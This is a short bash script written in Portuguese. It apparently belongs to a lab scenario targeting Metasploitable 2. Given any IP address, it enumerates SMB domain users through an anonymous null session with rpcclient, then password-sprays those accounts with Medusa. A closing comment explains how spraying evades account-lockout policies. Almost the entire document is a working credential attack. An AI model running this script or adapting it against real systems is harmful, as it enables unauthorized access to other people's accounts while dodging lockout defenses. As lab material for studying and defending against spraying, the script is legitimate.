#!/usr/bin/env bash
# Cenario 3 - Password spraying em SMB com enumeracao de usuarios
# Uso: ./ataque_smb_spray.sh <IP_ALVO>
# Ex.: ./ataque_smb_spray.sh 192.168.56.102
set -eu
ALVO="${1:?Informe o IP do alvo. Ex.: ./ataque_smb_spray.sh 192.168.56.102}"
DIR="$(cd "$(dirname "$0")/.." && pwd)"

echo "[1/3] Enumerando usuarios via rpcclient (sessao nula)..."
rpcclient -U "" -N "$ALVO" -c "enumdomusers" 2>/dev/null \
  | sed -E 's/user:\[([^]]+)\].*/\1/' \
  | tee "$DIR/wordlists/usuarios_smb.txt"

echo
echo "[2/3] Password spraying com Medusa (1 senha x N usuarios)..."
echo "     OBS: contra o Metasploitable 2 (Samba 3.0.20) o modulo smbnt funciona."
echo "     Contra Samba 4.x moderno ele pode gerar FALSOS POSITIVOS; nesse caso"
echo "     use o script smb_spray_verificado.sh para validar."
for SENHA in $(cat "$DIR/wordlists/senhas_spray.txt"); do
  echo ">>> Testando senha: $SENHA"
  medusa -h "$ALVO" -U "$DIR/wordlists/usuarios_smb.txt" -p "$SENHA" -M smbnt \
    | grep -E "ACCOUNT FOUND" || true
done

echo
echo "[3/3] Validacao real das credenciais encontradas (smbclient)..."
echo "     Rode: ./scripts/smb_spray_verificado.sh $ALVO 445 wordlists/usuarios_smb.txt '<SENHA>'"

# Por que spraying?
#   Em vez de muitas senhas contra 1 usuario (dispara bloqueio de conta),
#   testa-se 1 senha comum contra muitos usuarios. Respeite janelas de tempo
#   entre rodadas para nao estourar politicas de lockout.
